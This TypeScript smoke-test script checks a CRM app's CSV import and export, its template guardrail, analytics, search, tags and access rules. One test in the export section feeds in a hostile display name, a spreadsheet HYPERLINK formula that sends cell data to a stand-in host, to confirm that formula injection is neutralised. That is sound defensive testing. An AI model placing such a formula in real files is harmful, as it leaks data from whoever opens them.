/**
 * Phase 6 verification:
 *  - CSV/Sales-Navigator import parsing (pure): header aliases, first/last name,
 *    channel inference, skip nameless rows
 *  - anti-generic guardrail (pure): flags clichés/placeholders, passes specific copy
 *  - analytics: stage funnel sums, reply-rate by channel, median time-to-reply
 *  - full-text search over contacts + journal
 *  - templates CRUD + tags set/normalize, and founder can't tag a member's card
 *
 * Usage: npx tsx scripts/smoke-support.ts   (DB parts need DATABASE_URL)
 * Run AFTER npm run db:apply.
 */
import { parseCsv, parseImport } from "@/lib/import-csv";
import {
  contactsToCsv,
  escapeCsvCell,
  exportFilename,
  neutralizeFormula,
  toCsv,
  UTF8_BOM,
} from "@/lib/csv-export";
import type { Contact } from "@/lib/types";
import { checkTemplated } from "@/lib/guardrail";
import { bucketToday, relationshipHealth } from "@/lib/followup";


try {
  (process as { loadEnvFile?: (p: string) => void }).loadEnvFile?.(".env.local");
} catch {
  /* rely on process.env */
}

let failures = 0;
function check(label: string, ok: boolean) {
  console.log(`${ok ? "  ✓" : "  ✗"} ${label}`);
  if (!ok) failures++;
}

async function main() {
  console.log("CSV import (pure):");
  check("parseCsv handles quoted commas", parseCsv('a,"b,c",d').length === 1 && parseCsv('a,"b,c",d')[0][1] === "b,c");
  const salesNav = parseImport(
    `First Name,Last Name,Company,Title,Profile Url
Jane,Doe,Acme,CEO,https://www.linkedin.com/in/janedoe
,,Ghost Co,,
Bob,Roe,Kite,CTO,`,
  );
  check("maps Sales-Nav headers + joins first/last", salesNav.contacts[0]?.name === "Jane Doe" && salesNav.contacts[0]?.role_title === "CEO");
  check("infers linkedin channel from profile url", salesNav.contacts[0]?.channel === "linkedin");
  check("skips a nameless row", salesNav.skipped === 1 && salesNav.contacts.length === 2);
  const emails = parseImport(`name,email\nAda Lovelace,ada@x.com`);
  check("infers email channel when only email present", emails.contacts[0]?.channel === "email" && emails.contacts[0]?.email === "ada@x.com");

  console.log("CSV export (pure):");
  check("plain values are left alone", escapeCsvCell("Nordic Studio") === "Nordic Studio");
  check("a comma forces quoting", escapeCsvCell("Meyer, Lucas") === '"Meyer, Lucas"');
  check("embedded quotes are doubled", escapeCsvCell('He said "hi"') === '"He said ""hi"""');
  check("newlines are quoted, not left to break the row", escapeCsvCell("line1\nline2") === '"line1\nline2"');
  check("null/undefined become empty", escapeCsvCell(null) === "" && escapeCsvCell(undefined) === "");
  check("tags array joins", escapeCsvCell(["lisbon", "warm"]) === "lisbon warm");

  // Formula injection: contact names can come from a prospect's own Gmail
  // display name, so they are untrusted input that Excel would otherwise run.
  check("= formula is neutralised", neutralizeFormula("=1+1").startsWith("'"));
  check("+ formula is neutralised", neutralizeFormula("+1").startsWith("'"));
  check("- formula is neutralised", neutralizeFormula("-1").startsWith("'"));
  check("@ formula is neutralised", neutralizeFormula("@SUM(A1)").startsWith("'"));
  check("tab-prefixed is neutralised", neutralizeFormula("\tcmd").startsWith("'"));
  check("an ordinary name is untouched", neutralizeFormula("Lucas Meyer") === "Lucas Meyer");
  check(
    "a hostile display name cannot execute",
    escapeCsvCell('=HYPERLINK("http://evil.test?"&A1,"Invoice")').startsWith(`"'=HYPERLINK`),
  );

  const csvOut = toCsv(["a", "b"], [["1", "2"], ["3", "4"]]);
  check("toCsv writes CRLF rows Excel expects", csvOut === "a,b\r\n1,2\r\n3,4");

  const sample: Contact = {
    id: "c1", owner_id: "o1", name: "Meyer, Lucas", company: "Nordic Studio", role_title: "Founder",
    channel: "email", stage: "contacted", digest: "Warm Lisbon intro", unread: true,
    last_activity_at: "2026-07-30T09:15:00.000Z", email: "lucas@nordicstudio.co",
    gmail_thread_id: null, linkedin_url: null, snooze_until: null,
    next_meeting_at: null, next_meeting_link: null, tags: ["lisbon", "warm"],
  };
  const boardCsv = contactsToCsv([sample]);
  check("export starts with a UTF-8 BOM so Excel reads accents", boardCsv.startsWith(UTF8_BOM));
  check("stage is exported as its UI label", boardCsv.includes("Reached out"));
  check("a comma in a name stays one field", boardCsv.includes('"Meyer, Lucas"'));

  // The export's first seven columns use header names the importer knows, so a
  // file can be edited in Excel and brought straight back in.
  const roundTrip = parseImport(boardCsv.slice(UTF8_BOM.length));
  check("an exported board re-imports", roundTrip.contacts.length === 1);
  check(
    "…with name, company, title, email intact",
    roundTrip.contacts[0]?.name === "Meyer, Lucas" &&
      roundTrip.contacts[0]?.company === "Nordic Studio" &&
      roundTrip.contacts[0]?.role_title === "Founder" &&
      roundTrip.contacts[0]?.email === "lucas@nordicstudio.co",
  );
  check("…and the note survives as the hook", roundTrip.contacts[0]?.hook === "Warm Lisbon intro");

  check(
    "filename is dated and slugged",
    exportFilename("Alice Smith", new Date("2026-07-31T00:00:00Z")) === "slid-alice-smith-2026-07-31.csv",
  );
  check("filename copes with a missing name", exportFilename(null, new Date("2026-07-31T00:00:00Z")) === "slid-board-2026-07-31.csv");

  console.log("anti-generic guardrail (pure):");
  check("flags a cliché template", checkTemplated("Hi there, I hope this email finds you well. Just circling back!").tooTemplated);
  check("flags an unfilled placeholder", checkTemplated("Hey {{name}}, quick question for you.").tooTemplated);
  check("passes specific, personal copy", !checkTemplated("Marcus — for a 6-asset batch we turn around in 5 business days, proof on day 3.").tooTemplated);

  console.log("relationship health + today buckets (pure):");
  const now = Date.now();
  const day = 86_400_000;
  const noon = new Date(now);
  noon.setHours(12, 0, 0, 0);
  const mk = (over: Partial<Contact>): Contact => ({
    id: crypto.randomUUID(), owner_id: "o", name: "X", company: null, role_title: null,
    channel: "email", stage: "queued", digest: null, unread: false,
    last_activity_at: new Date(now).toISOString(), email: null, gmail_thread_id: null,
    linkedin_url: null, snooze_until: null, next_meeting_at: null, next_meeting_link: null,
    tags: [], ...over,
  });
  check("unread → active", relationshipHealth(mk({ unread: true }), now) === "active");
  check("won → active", relationshipHealth(mk({ stage: "won" }), now) === "active");
  check("contacted fresh → warm", relationshipHealth(mk({ stage: "contacted" }), now) === "warm");
  check("queued fresh → cold", relationshipHealth(mk({ stage: "queued" }), now) === "cold");
  check("snoozed → dormant", relationshipHealth(mk({ snooze_until: new Date(now + day).toISOString() }), now) === "dormant");
  check("contacted long-quiet → dormant", relationshipHealth(mk({ stage: "contacted", last_activity_at: new Date(now - 10 * day).toISOString() }), now) === "dormant");

  const b = bucketToday(
    [
      mk({ unread: true }),
      mk({ unread: true, triage: "quick_ack" }),
      mk({ next_meeting_at: noon.toISOString() }),
      mk({ stage: "contacted", last_activity_at: new Date(now - 4 * day).toISOString() }),
      mk({ stage: "contacted", last_activity_at: new Date(now - 8 * day).toISOString() }),
      mk({ snooze_until: new Date(now + day).toISOString() }),
    ],
    now,
  );
  check("reply / quick-ack split by triage", b.replies.length === 1 && b.quickAck.length === 1);
  check("meeting today bucketed", b.meetings.length === 1);
  check("due vs quiet split by staleness", b.due.length === 1 && b.quiet.length === 1);
  check("snoozed excluded from Today", [...b.replies, ...b.quickAck, ...b.meetings, ...b.due, ...b.quiet].every((c) => !c.snooze_until));

  if (!process.env.DATABASE_URL) {
    console.log("\n(skipping DB checks — DATABASE_URL not set)");
    return finish();
  }

  const { getAnalytics } = await import("@/lib/analytics");
  const { search } = await import("@/lib/search");
  const { listTemplates, createTemplate, deleteTemplate } = await import("@/lib/templates");
  const { setTags, getBoard, addContact } = await import("@/lib/queries");
  type S = import("@/lib/session").AppSession;
  const A = "00000000-0000-0000-0000-00000000000a";
  const ALICE: S = { userId: A, role: "member", name: "Alice" };
  const FOUNDER: S = { userId: "00000000-0000-0000-0000-000000000001", role: "founder", name: "Priya" };
  const MARCUS = "a0000000-0000-0000-0000-000000000003";
  const SOFIA = "a0000000-0000-0000-0000-000000000002";

  console.log("analytics:");
  const an = await getAnalytics(ALICE, A);
  const stageSum = Object.values(an.stageCounts).reduce((s, n) => s + n, 0);
  check("stage funnel sums to total contacts", stageSum === an.totalContacts && an.totalContacts > 0);
  check("reply rates are in [0,1] per channel", an.byChannel.length > 0 && an.byChannel.every((c) => c.replyRate >= 0 && c.replyRate <= 1));
  check("median time-to-reply is null or a number", an.medianTimeToReplyHours === null || typeof an.medianTimeToReplyHours === "number");
  check("win rate in [0,1]", an.winRate >= 0 && an.winRate <= 1);
  check("live signals are non-negative numbers", [an.activePipeline, an.dueNow, an.unread, an.meetingsUpcoming, an.avgTouchesPerContact].every((n) => typeof n === "number" && n >= 0));
  check("weekly activity has 8 buckets", Array.isArray(an.weekly) && an.weekly.length === 8);
  check("topTags is an array of {tag,n}", Array.isArray(an.topTags) && an.topTags.every((t) => typeof t.tag === "string" && typeof t.n === "number"));

  console.log("search:");
  const t = await search(ALICE, A, "turnaround");
  check("journal-body search finds Marcus", t.some((h) => h.id === MARCUS));
  const byName = await search(ALICE, A, "Lucas");
  check("name search finds Lucas", byName.some((h) => h.name.includes("Lucas")));
  check("empty query returns nothing", (await search(ALICE, A, "   ")).length === 0);

  console.log("tasks (board-wide):");
  const { addTask, listOwnerTasks } = await import("@/lib/ai-store");
  const taskBody = `Follow up on the deck ${Date.now()}`;
  await addTask(ALICE, MARCUS, taskBody, "manual");
  const ownerTasks = await listOwnerTasks(ALICE, A);
  const mine = ownerTasks.find((t) => t.body === taskBody);
  check("listOwnerTasks returns the task joined to its contact", !!mine && !!mine.contact_name && mine.contact_id === MARCUS);
  check("open tasks sort before done", ownerTasks.every((t, i) => i === 0 || !(ownerTasks[i - 1].done && !t.done)));
  check("a member cannot see another owner's tasks", (await listOwnerTasks(ALICE, FOUNDER.userId)).length === 0);

  console.log("templates:");
  const before = await listTemplates(ALICE);
  check("seeded templates load", before.length >= 2);
  const made = await createTemplate(ALICE, `Test ${Date.now()}`, "Specific body with a 5-day turnaround.");
  check("createTemplate returns it", !!made.id);
  await deleteTemplate(ALICE, made.id);
  check("deleteTemplate removes it", (await listTemplates(ALICE)).every((x) => x.id !== made.id));

  console.log("tags:");
  const tagged = await setTags(ALICE, SOFIA, ["Hot", "dtc", "hot "]);
  check("setTags normalizes (trim/lowercase/dedupe)", JSON.stringify(tagged?.tags) === JSON.stringify(["hot", "dtc"]));
  const board = await getBoard(ALICE, A);
  check("tags appear on the board", board.find((c) => c.id === SOFIA)?.tags.includes("hot") === true);
  const denied = await setTags(FOUNDER, SOFIA, ["nope"]);
  check("founder cannot tag a member's card", denied === null);

  console.log("bulk import → board:");
  const stamp = Date.now();
  const parsed = parseImport(`name,company,email\nImport One ${stamp},Acme,one${stamp}@x.com`);
  for (const c of parsed.contacts) await addContact(ALICE, c);
  const board2 = await getBoard(ALICE, A);
  check("imported contact lands on the board", board2.some((c) => c.name === `Import One ${stamp}`));
}

function finish() {
  console.log(failures === 0 ? "\n✓ Phase 6 smoke passed" : `\n✗ ${failures} check(s) failed`);
  process.exit(failures === 0 ? 0 : 1);
}

main().then(finish).catch((err) => {
  console.error("✗ smoke-support failed to run:", err);
  process.exit(1);
});
